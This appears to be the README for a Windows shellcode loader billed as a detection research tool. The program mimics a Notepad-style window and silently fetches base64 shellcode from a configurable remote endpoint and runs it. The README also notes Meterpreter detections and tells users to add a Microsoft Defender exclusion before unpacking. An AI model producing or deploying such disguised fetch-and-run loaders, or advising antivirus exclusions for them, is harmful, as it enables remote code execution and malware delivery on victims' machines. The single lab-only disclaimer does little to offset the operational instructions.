NorthDetect Loader 0.2.0
Windows Execution & Security Detection Research Tool

One Windows program, Anteckningar-endpoint.exe. When it starts it opens a
window with a text field, menus and a status bar, and asks a REST endpoint
for its payload. With the reference endpoint, the payload opens Calculator.

  Anteckningar-endpoint.exe   the program
  endpoint.txt                the address it asks, one line
  Readme.txt                  this text
  SHA256SUMS                  the checksums of the first two files

The address is in endpoint.txt, next to the program. The program reads the
file at every start. Put any http:// or https:// address there that answers
with JSON:

  {"payload": "<shellcode in base64>"}

As shipped, the file holds http://127.0.0.1:8000/payload: the reference
endpoint on the same machine. For an endpoint on another machine, change the
line, for example to http://10.0.0.5:8000/payload. No new build is needed.
Without the file, the program asks the address it was built with.

To see the program work:

1. Start the reference endpoint. It needs Python 3 and answers with the demo
   payload. On the same machine as the program:

     python endpoint_server.py

   On another machine, give the address of that machine:

     python endpoint_server.py --host 10.0.0.5

2. Start Anteckningar-endpoint.exe. The endpoint's window shows a line for
   the request, 127.0.0.1 GET /payload 200, and Calculator opens.

The program says nothing when the endpoint does not answer: the window opens
and nothing else happens. Then check the line in the endpoint's window.

Isolated lab environment only, or systems you have permission to test.

Microsoft Defender has found Trojan:Win64/Meterpreter.E in programs that hold
the demo payload. What it does with this program, which fetches the payload,
has not been tested. Expect detection and removal: add the folder to
Defender's exclusions before you unpack or run the files:

  Add-MpPreference -ExclusionPath C:\labb

Check the files against SHA256SUMS before you run them. Read more in the
project's documentation on GitHub. A Swedish README is there too (README.sv.md).
